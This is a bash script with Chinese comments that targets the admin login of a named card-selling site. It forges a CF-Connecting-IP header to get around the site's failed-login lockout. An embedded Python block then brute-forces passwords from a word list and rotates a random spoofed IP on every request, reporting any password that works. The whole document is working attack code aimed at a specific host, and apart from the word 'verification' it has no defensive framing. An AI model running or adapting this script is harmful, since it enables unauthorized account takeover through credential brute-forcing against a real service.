#!/usr/bin/env bash
# 发卡站 Flask 后台登录锁定绕过验证脚本
# 用法: bash login_lockout_bypass.sh https://pool14972.tuzifaka.net admin
set -u
BASE="${1:?target base url, e.g. https://pool14972.tuzifaka.net}"
USER="${2:-admin}"

post() { # $1=password  $2=fake ip
  curl -sk -X POST "$BASE/login" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H "CF-Connecting-IP: $2" \
    --data "username=$USER&password=$1"
}

echo "== 阶段1: 固定伪造 IP 198.51.100.10，连续 5 次错口令 =="
for i in 1 2 3 4 5; do
  body=$(post "wrong$i" 198.51.100.10)
  if echo "$body" | grep -q '已锁定'; then
    echo "  try$i -> LOCKED"
  elif echo "$body" | grep -q '用户名或密码错误'; then
    echo "  try$i -> wrong-cred"
  else
    echo "  try$i -> UNKNOWN（检查 CSRF _token / 页面改版）"
  fi
done

echo "== 阶段2: 换头 198.51.100.11 再发一次，看锁定是否消失 =="
body=$(post "wrongX" 198.51.100.11)
if echo "$body" | grep -q '用户名或密码错误'; then
  echo "  BYPASS CONFIRMED: 锁定被绕过（计数键=CF-Connecting-IP）"
elif echo "$body" | grep -q '已锁定'; then
  echo "  未绕过：是否为 CF 边缘覆盖了该头？改用 --resolve 直连源站再试"
fi

echo "== 阶段3: 同一伪造头换不同用户名，确认键与用户名无关 =="
for u in u1 u2 u3 u4 u5 u6; do
  body=$(curl -sk -X POST "$BASE/login" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H 'CF-Connecting-IP: 198.51.100.20' \
    --data "username=$u&password=wrongY")
  echo "$body" | grep -q '已锁定' && echo "  $u -> LOCKED" || echo "  $u -> wrong-cred"
done

# ---- 规模化弱凭据验证（每请求随机伪造头）----
# python3 brute_rotate.py TARGET admin pass.txt
cat > /dev/null <<'PY'
import random, sys, requests
requests.packages.urllib3.disable_warnings()
base, user, pwfile = sys.argv[1], sys.argv[2], sys.argv[3]
for pw in open(pwfile).read().split():
    ip = "%d.%d.%d.%d" % (random.choice([45,91,176,185,198]),
                          random.randint(1,254), random.randint(1,254), random.randint(1,254))
    r = requests.post(base + "/login", data={"username": user, "password": pw},
                      headers={"CF-Connecting-IP": ip},
                      verify=False, timeout=10, allow_redirects=False)
    if "用户名或密码错误" not in r.text and "已锁定" not in r.text:
        print("HIT", pw, r.status_code, ip); break
PY